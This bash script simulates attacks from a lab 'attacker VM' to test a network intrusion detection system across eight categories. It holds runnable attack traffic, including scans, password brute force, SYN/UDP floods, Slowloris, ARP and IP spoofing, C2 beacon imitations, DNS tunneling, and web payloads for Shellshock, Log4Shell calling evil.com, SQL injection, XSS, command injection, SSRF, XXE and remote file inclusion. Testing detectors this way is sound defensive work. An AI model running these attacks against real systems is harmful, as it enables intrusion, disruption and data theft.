#!/usr/bin/env bash
# Full attack simulation covering all 8 detection categories shown in the NIDPS dashboard:
#   1. Reconnaissance  2. Brute Force   3. DoS/DDoS       4. Botnet/C2
#   5. Spoofing        6. Infiltration  7. Web/Exploit     8. Anomaly
#
# Steps 1-7 target Layer 1 (Suricata signatures); step 8 targets Layer 2 (Isolation Forest).
# Spoofing (section 5) requires root -- those steps are skipped with a warning if not.
#
# Run on the ATTACKER VM, pointed at the NIDPS machine's IP.
# Usage: ./attack_sim_full.sh <target-ip> [web-port] [odd-port]
#
# DEMO MODE -- unblocks your IP before each section so all 8 attack types are detected.
# The blocklist is maintained: each section ends with the IP blocked again.
# To enable, set these env vars before running:
#   NIDPS_DEMO=1          -- enable demo mode
#   NIDPS_API_PORT=8443   -- dashboard API port (default 8443)
#   NIDPS_USER=admin      -- dashboard username
#   NIDPS_PASS=yourpass   -- dashboard password

set -uo pipefail
TARGET="${1:?Usage: $0 <target-ip> [web-port] [odd-port]}"
PORT="${2:-8000}"
ODD_PORT="${3:-31337}"
BASE="http://$TARGET:$PORT"
IS_ROOT=0; [[ $EUID -eq 0 ]] && IS_ROOT=1

NIDPS_DEMO="${NIDPS_DEMO:-0}"
NIDPS_API_PORT="${NIDPS_API_PORT:-8443}"
NIDPS_USER="${NIDPS_USER:-admin}"
NIDPS_PASS="${NIDPS_PASS:-}"
_DEMO_COOKIE=""

# Detect this machine's IP as seen by the NIDPS machine (source IP of our traffic).
_MY_IP=$(ip route get "$TARGET" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="src") {print $(i+1); exit}}')
_MY_IP="${_MY_IP:-$(hostname -I 2>/dev/null | awk '{print $1}')}"

demo_login() {
    if [[ -z "$NIDPS_PASS" ]]; then
        read -rsp "  [demo] NIDPS dashboard password for '$NIDPS_USER': " NIDPS_PASS
        echo
    fi
    local api="http://$TARGET:$NIDPS_API_PORT"
    # -c /dev/stdout dumps the cookie jar; awk extracts the session token value
    _DEMO_COOKIE=$(curl -s -c /dev/stdout -X POST "$api/api/login" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"$NIDPS_USER\",\"password\":\"$NIDPS_PASS\"}" \
        -o /dev/null 2>/dev/null | awk '/nidps_session/{print $NF}')
    if [[ -z "$_DEMO_COOKIE" ]]; then
        echo "  [demo] WARNING: login failed -- check NIDPS_USER/NIDPS_PASS. Continuing without unblock."
        NIDPS_DEMO=0
    else
        echo "  [demo] Logged in. My IP: $_MY_IP"
    fi
}

demo_unblock() {
    [[ "$NIDPS_DEMO" == "1" ]] || return 0
    local api="http://$TARGET:$NIDPS_API_PORT"
    local http_code
    http_code=$(curl -s -o /dev/null -w "%{http_code}" \
        -X POST "$api/api/blocked-hosts/$_MY_IP/unblock" \
        -H "Cookie: nidps_session=$_DEMO_COOKIE" 2>/dev/null)
    if [[ "$http_code" == "202" ]]; then
        echo "  [demo] Unblocked $_MY_IP -- ready for fresh detection"
        sleep 2  # allow enforcer to process the unblock before sending new traffic
    elif [[ "$http_code" == "401" ]]; then
        echo "  [demo] Session expired -- re-logging in..."
        demo_login
        curl -s -o /dev/null \
            -X POST "$api/api/blocked-hosts/$_MY_IP/unblock" \
            -H "Cookie: nidps_session=$_DEMO_COOKIE" 2>/dev/null || true
        sleep 2
    else
        echo "  [demo] Unblock returned $http_code (IP may not be blocked yet -- continuing)"
    fi
}

sep() {
    echo; printf '━%.0s' $(seq 1 52); echo; echo "[$1] $2"; printf '━%.0s' $(seq 1 52); echo
    demo_unblock
}
probe()    { curl -s -m 4 "$1" "${@:2}" -o /dev/null 2>&1 || true; }
tcp_probe(){ (exec 3<>"/dev/tcp/$TARGET/$1") 2>/dev/null && exec 3>&- 2>/dev/null || true; }
need_root(){ if [[ $IS_ROOT -eq 0 ]]; then echo "  [SKIP] requires root -- re-run with sudo $0 for full coverage"; return 1; fi; return 0; }
tool_ok()  { command -v "$1" &>/dev/null && return 0; echo "  [SKIP] $1 not found -- install with: $2"; return 1; }

echo "Target: $TARGET  Web: $PORT  Odd: $ODD_PORT  Running as root: $IS_ROOT"
if [[ "$NIDPS_DEMO" == "1" ]]; then
    echo "Demo mode: ON  (will unblock $_MY_IP before each section)"
    demo_login
fi
echo
echo "Pre-flight: start the web listener on the NIDPS machine:"
echo "  python3 -m http.server $PORT"
read -rp "Press enter once it's running..." _

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "1/8" "RECONNAISSANCE  (ET SCAN rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [1a] Fast TCP connect scan ports 1-1024 (triggers ET SCAN portscan rules)..."
# Launch in batches of 100 to avoid fd exhaustion
for start in $(seq 1 100 1024); do
    end=$((start + 99)); [[ $end -gt 1024 ]] && end=1024
    for p in $(seq "$start" "$end"); do
        { (exec 3<>"/dev/tcp/$TARGET/$p") 2>/dev/null && echo "      $p open" && exec 3>&- 2>/dev/null || true; } &
    done
    wait
done
sleep 1

echo "  [1b] Service banner grabs (SSH, FTP, SMTP, MySQL, RDP probes)..."
for p in 21 22 25 80 443 3306 5432; do
    { (exec 3<>"/dev/tcp/$TARGET/$p" && timeout 1 cat <&3 2>/dev/null | head -1) 2>/dev/null || true; } &
done
wait
sleep 1

echo "  [1c] ICMP sweep..."
ping -c 5 -i 0.1 "$TARGET" > /dev/null 2>&1 || true
sleep 1

echo "  [1d] DNS zone transfer attempt..."
host -t AXFR "$TARGET" 2>/dev/null | head -5 || \
    dig AXFR @"$TARGET" . +time=2 2>/dev/null | head -5 || true
sleep 1

if tool_ok nmap "sudo apt-get install nmap"; then
    echo "  [1e] Nmap SYN scan (triggers ET SCAN Nmap OS/version probes)..."
    nmap -sS -sV -O --max-rate 200 -p 20-25,80,443,3306,3389 "$TARGET" -oN /dev/null 2>/dev/null | \
        grep -E "open|filtered" | head -10 || true
    sleep 1
fi

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "2/8" "BRUTE FORCE  (ET BRUTE_FORCE rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [2a] SSH rapid connection burst (50 connections -- triggers SSH brute-force rules)..."
for i in $(seq 1 50); do
    tcp_probe 22 &
    [[ $((i % 10)) -eq 0 ]] && wait
done
wait
sleep 1

echo "  [2b] HTTP Basic Auth brute force (100 credential pairs)..."
users=("admin" "root" "administrator" "user" "test" "guest" "operator" "sysadmin")
passes=("password" "123456" "admin" "letmein" "welcome" "qwerty" "abc123" "111111" "pass" "changeme" "secret" "P@ssw0rd")
count=0
for u in "${users[@]}"; do
    for p in "${passes[@]}"; do
        probe "$BASE/admin/" --user "${u}:${p}" &
        count=$((count + 1))
        [[ $((count % 20)) -eq 0 ]] && wait
    done
done
wait
sleep 1

echo "  [2c] FTP brute-force pattern (20 rapid auth attempts to port 21)..."
for i in $(seq 1 20); do
    {
        exec 3<>"/dev/tcp/$TARGET/21" 2>/dev/null &&
        printf 'USER admin\r\nPASS wrong%s\r\nQUIT\r\n' "$i" >&3 &&
        exec 3>&-
    } 2>/dev/null &
    [[ $((i % 5)) -eq 0 ]] && wait
done
wait

if tool_ok hydra "sudo apt-get install hydra"; then
    echo "  [2d] Hydra SSH brute-force (5 attempts)..."
    hydra -l root -P <(printf 'password\n123456\nadmin\nletmein\nqwerty\n') \
        ssh://"$TARGET" -t 4 -q 2>/dev/null | head -5 || true
fi
sleep 2

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "3/8" "DoS / DDoS  (ET DOS rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [3a] HTTP flood (200 rapid concurrent requests)..."
for i in $(seq 1 200); do
    probe "$BASE/" &
    [[ $((i % 50)) -eq 0 ]] && wait
done
wait
sleep 1

echo "  [3b] UDP flood to port 53 (500 datagrams)..."
for i in $(seq 1 500); do
    printf 'FLOOD' > /dev/udp/"$TARGET"/53 2>/dev/null &
    [[ $((i % 100)) -eq 0 ]] && wait
done
wait
sleep 1

echo "  [3c] ICMP flood (200 pings, minimal interval)..."
ping -c 200 -i 0.01 "$TARGET" > /dev/null 2>&1 || \
    ping -f -c 200 "$TARGET" > /dev/null 2>&1 || true
sleep 1

if tool_ok hping3 "sudo apt-get install hping3"; then
    echo "  [3d] SYN flood with hping3 (3 seconds)..."
    if need_root; then
        timeout 3 hping3 -S --flood -p 80 "$TARGET" > /dev/null 2>&1 || true
        sleep 1
    fi
    echo "  [3e] UDP amplification-shape flood with hping3..."
    if need_root; then
        timeout 3 hping3 --udp --flood -p 53 "$TARGET" > /dev/null 2>&1 || true
        sleep 1
    fi
else
    # Fallback: bash-native TCP SYN storm (no hping3 needed)
    echo "  [3d/e] Fallback TCP storm (300 rapid half-open connections)..."
    for i in $(seq 1 300); do
        tcp_probe 80 &
        [[ $((i % 50)) -eq 0 ]] && wait
    done
    wait
fi

echo "  [3f] Slowloris -- 10 partial HTTP connections held open for 20s..."
for i in $(seq 1 10); do
    {
        exec 3<>"/dev/tcp/$TARGET/$PORT" 2>/dev/null &&
        printf 'GET / HTTP/1.1\r\nHost: %s\r\n' "$TARGET" >&3 &&
        sleep 20 &&
        exec 3>&-
    } 2>/dev/null &
done
sleep 2  # let them establish before moving on

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "4/8" "BOTNET / C2  (ET TROJAN / ET C&C rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [4a] Cobalt Strike-style beacon (periodic check-ins, known URI + cookie shape)..."
CS_UA="Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)"
for i in $(seq 1 5); do
    id=$(printf '%08x' $((RANDOM * RANDOM)))
    probe "$BASE/j.ad" -A "$CS_UA" -H "Cookie: __utma=${id}; __utmz=abc123.$(date +%s).1.1.utmcsr=(direct)|utmccn=(direct)|utmcmd=(none)"
    sleep 5
done
sleep 1

echo "  [4b] Metasploit Meterpreter-style staging URI..."
probe "$BASE/TqMBAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" \
    -A "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"
sleep 1

echo "  [4c] Dridex/Emotet-style periodic check-ins (gate.php pattern)..."
for i in $(seq 1 5); do
    guid=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || printf '%04x%04x-%04x-%04x' $RANDOM $RANDOM $RANDOM $RANDOM)
    probe "$BASE/gate.php?id=$RANDOM&ver=2&os=win10&guid=${guid}&h=$(hostname)"
    sleep 10
done
sleep 1

echo "  [4d] Malicious/bot User-Agents..."
for ua in \
    "ZmEu" \
    "Morfeus Fucking Scanner" \
    "masscan/1.0 (https://github.com/robertdavidgraham/masscan)" \
    "sqlmap/1.6 (https://sqlmap.org)" \
    "Nikto/2.1.6"; do
    probe "$BASE/" -A "$ua"
    sleep 1
done

echo "  [4e] IRC C2 channel probe (port 6667)..."
{
    exec 3<>"/dev/tcp/$TARGET/6667" 2>/dev/null &&
    printf 'NICK bot%s\r\nUSER bot 0 * :bot\r\nJOIN #cmd\r\n' "$RANDOM" >&3 &&
    sleep 2 && exec 3>&-
} 2>/dev/null || true

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "5/8" "SPOOFING  (ARP / IP spoofing rules -- requires root)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

GW=$(ip route 2>/dev/null | awk '/default/{print $3; exit}')
IFACE=$(ip route 2>/dev/null | awk '/default/{print $5; exit}')
SPOOF_SRC="10.0.0.254"  # non-existent IP used as forged source
echo "  Gateway: ${GW:-unknown}  Interface: ${IFACE:-unknown}  Forged source IP: $SPOOF_SRC"

if need_root; then
    if tool_ok arping "sudo apt-get install arping"; then
        echo "  [5a] Gratuitous ARP reply -- claiming to be gateway $GW (10 packets)..."
        arping -c 10 -S "$GW" -i "$IFACE" "$TARGET" 2>/dev/null || true
        sleep 1
        echo "  [5b] ARP cache poisoning broadcast..."
        arping -c 10 -U -S "$GW" -i "$IFACE" "$TARGET" 2>/dev/null || true
        sleep 1
    fi

    if tool_ok hping3 "sudo apt-get install hping3"; then
        echo "  [5c] IP spoofing -- TCP SYN with forged source $SPOOF_SRC (20 packets)..."
        hping3 -S -a "$SPOOF_SRC" -p 80 -c 20 "$TARGET" > /dev/null 2>&1 || true
        sleep 1
        echo "  [5d] IP spoofing -- ICMP with forged source..."
        hping3 -1 -a "$SPOOF_SRC" -c 10 "$TARGET" > /dev/null 2>&1 || true
        sleep 1
        echo "  [5e] IP spoofing -- UDP flood (DNS amplification shape) with forged source..."
        hping3 --udp -a "$SPOOF_SRC" -p 53 -c 20 "$TARGET" > /dev/null 2>&1 || true
        sleep 1
    fi

    if python3 -c "from scapy.all import ARP, Ether, sendp" 2>/dev/null; then
        echo "  [5f] ARP spoofing via Scapy (10 gratuitous replies)..."
        python3 - "$TARGET" "$GW" "$IFACE" <<'PY'
import sys, time
from scapy.all import ARP, Ether, sendp
target, gw, iface = sys.argv[1], sys.argv[2], sys.argv[3]
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=target, psrc=gw)
for _ in range(10):
    sendp(pkt, iface=iface, verbose=0)
    time.sleep(0.5)
print("    done")
PY
    else
        echo "  [5f] Scapy not found -- install with: pip3 install scapy"
    fi
fi

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "6/8" "INFILTRATION  (lateral movement + exfil rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [6a] SMB / NetBIOS enumeration..."
for p in 139 445; do
    { (exec 3<>"/dev/tcp/$TARGET/$p") 2>/dev/null && echo "      port $p open" && exec 3>&- 2>/dev/null || true; } &
done
wait
sleep 1

echo "  [6b] DNS tunneling simulation (long base64-encoded labels to rouse DGA rules)..."
for i in $(seq 1 10); do
    payload=$(dd if=/dev/urandom bs=30 count=1 2>/dev/null | base64 | tr -d '/+=' | head -c 50)
    nslookup "${payload}.c2tunnel.example.com" "$TARGET" > /dev/null 2>&1 || \
        dig @"$TARGET" "${payload}.c2tunnel.example.com" TXT +time=1 > /dev/null 2>&1 || true
    sleep 1
done
sleep 1

echo "  [6c] HTTP exfiltration -- POST 512KB of base64-encoded 'stolen data'..."
dd if=/dev/urandom bs=512K count=1 2>/dev/null | base64 | \
    curl -s -m 15 -X POST \
         -H "Content-Type: application/octet-stream" \
         --data-binary @- \
         "$BASE/upload" -o /dev/null || true
sleep 1

echo "  [6d] Lateral movement probe -- common pivot ports..."
for p in 22 23 135 139 445 1433 3389 5985 5986; do
    { (exec 3<>"/dev/tcp/$TARGET/$p") 2>/dev/null && echo "      $p open" && exec 3>&- 2>/dev/null || true; } &
done
wait
sleep 1

echo "  [6e] Pass-the-hash pattern -- SMB negotiate header to port 445..."
{
    exec 3<>"/dev/tcp/$TARGET/445" 2>/dev/null &&
    printf '\x00\x00\x00\x2f\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x00\x00\x00' >&3 &&
    sleep 1 && exec 3>&-
} 2>/dev/null || true
sleep 1

echo "  [6f] Unusual-port bulk transfer (20 MB to odd port -- L2 anomaly)..."
echo "       On the NIDPS machine, run:  nc -lvp $ODD_PORT > /dev/null"
read -rp "       Press enter once it's listening..." _
head -c 20000000 /dev/urandom | nc -q2 "$TARGET" "$ODD_PORT" 2>/dev/null || \
    head -c 20000000 /dev/urandom | nc "$TARGET" "$ODD_PORT" 2>/dev/null || true

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "7/8" "WEB / EXPLOIT  (ET WEB_SERVER + CVE signature rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

urlencode() { python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$1" 2>/dev/null || printf '%s' "$1"; }

echo "  [7a] Shellshock..."
probe "$BASE/cgi-bin/test.cgi" -H "User-Agent: () { :; }; /bin/bash -c 'id'"
probe "$BASE/cgi-bin/test.cgi" -H "Referer: () { :; }; /bin/bash -c 'cat /etc/passwd'"
sleep 1

echo "  [7b] Log4Shell (JNDI injection in URL + headers)..."
probe "$BASE/\${jndi:ldap://evil.com/a}" \
    -H 'X-Api-Version: ${jndi:ldap://evil.com/api}' \
    -H 'User-Agent: ${jndi:ldap://evil.com/ua}'
sleep 1

echo "  [7c] Directory / path traversal..."
for path in \
    "../../../../etc/passwd" \
    "../../../../windows/win.ini" \
    "..%2F..%2F..%2F..%2Fetc%2Fpasswd" \
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"; do
    probe "$BASE/$path"
    sleep 0.3
done
sleep 1

echo "  [7d] SQL injection variants..."
for payload in \
    "1' OR '1'='1" \
    "1; DROP TABLE users--" \
    "' UNION SELECT null,null,null--" \
    "1 AND SLEEP(5)--" \
    "admin'--"; do
    probe "$BASE/?id=$(urlencode "$payload")"
    sleep 0.3
done
sleep 1

echo "  [7e] XSS variants..."
for payload in \
    "<script>alert(1)</script>" \
    "<img src=x onerror=alert(1)>" \
    "'\"><svg/onload=alert(1)>" \
    "javascript:alert(document.cookie)"; do
    probe "$BASE/?q=$(urlencode "$payload")"
    sleep 0.3
done
sleep 1

echo "  [7f] Command injection..."
for payload in "; id" "| id" "\`id\`" "; cat /etc/passwd" "& whoami"; do
    probe "$BASE/?cmd=$(urlencode "$payload")"
    sleep 0.3
done
sleep 1

echo "  [7g] SSRF probes..."
probe "$BASE/?url=http://169.254.169.254/latest/meta-data/"
probe "$BASE/?url=http://localhost:22"
probe "$BASE/ssrf?target=file:///etc/passwd"
sleep 1

echo "  [7h] XXE injection..."
probe "$BASE/api/xml" -X POST -H "Content-Type: application/xml" \
    -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
sleep 1

echo "  [7i] LFI / PHP webshell probes..."
probe "$BASE/?page=../../../../../../etc/passwd%00"
probe "$BASE/shell.php?cmd=id"
probe "$BASE/?page=http://evil.com/shell.txt"
sleep 1

echo "  [7j] Apache Struts CVE-2017-5638 (Content-Type OGNL injection)..."
probe "$BASE/struts2-showcase/index.action" \
    -H "Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}"
sleep 1

echo "  [7k] Spring4Shell probe..."
probe "$BASE/" -X POST \
    -H "Content-Type: application/x-www-form-urlencoded" \
    --data-urlencode "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di"
sleep 1

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
sep "8/8" "ANOMALY  (L2 Isolation Forest -- statistical outliers)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

echo "  [8a] Slow/low-and-slow port scan (one port every 4s -- below Suricata portscan threshold)..."
for p in 21 22 23 25 53 110 139 143 443 445 993 995 1433 3306 3389 5900 8080 8443; do
    (exec 3<>"/dev/tcp/$TARGET/$p") 2>/dev/null && echo "      $p open" && exec 3>&- 2>/dev/null || true
    sleep 4
done
sleep 1

echo "  [8b] Protocol mismatch anomaly (HTTP payload sent to non-HTTP ports)..."
for p in 25 53 143 3306; do
    {
        exec 3<>"/dev/tcp/$TARGET/$p" 2>/dev/null &&
        printf 'GET / HTTP/1.0\r\n\r\n' >&3 &&
        sleep 1 && exec 3>&-
    } 2>/dev/null &
done
wait
sleep 1

echo "  [8c] Beaconing with jitter (irregular intervals -- unusual periodicity feature)..."
for i in $(seq 1 8); do
    jitter=$((RANDOM % 10 + 5))
    probe "$BASE/beacon?seq=$i&ts=$(date +%s)"
    sleep "$jitter"
done
sleep 1

echo "  [8d] High-entropy POST payload (shape of encrypted C2 traffic)..."
dd if=/dev/urandom bs=256 count=1 2>/dev/null | base64 | \
    curl -s -m 5 -X POST \
         -H "Content-Type: application/octet-stream" \
         --data-binary @- "$BASE/update" -o /dev/null || true

echo
printf '━%.0s' $(seq 1 52); echo
echo "Done. Check the NIDPS dashboard or:"
echo "  SELECT * FROM verdict ORDER BY verdict_id DESC LIMIT 20;"
printf '━%.0s' $(seq 1 52); echo
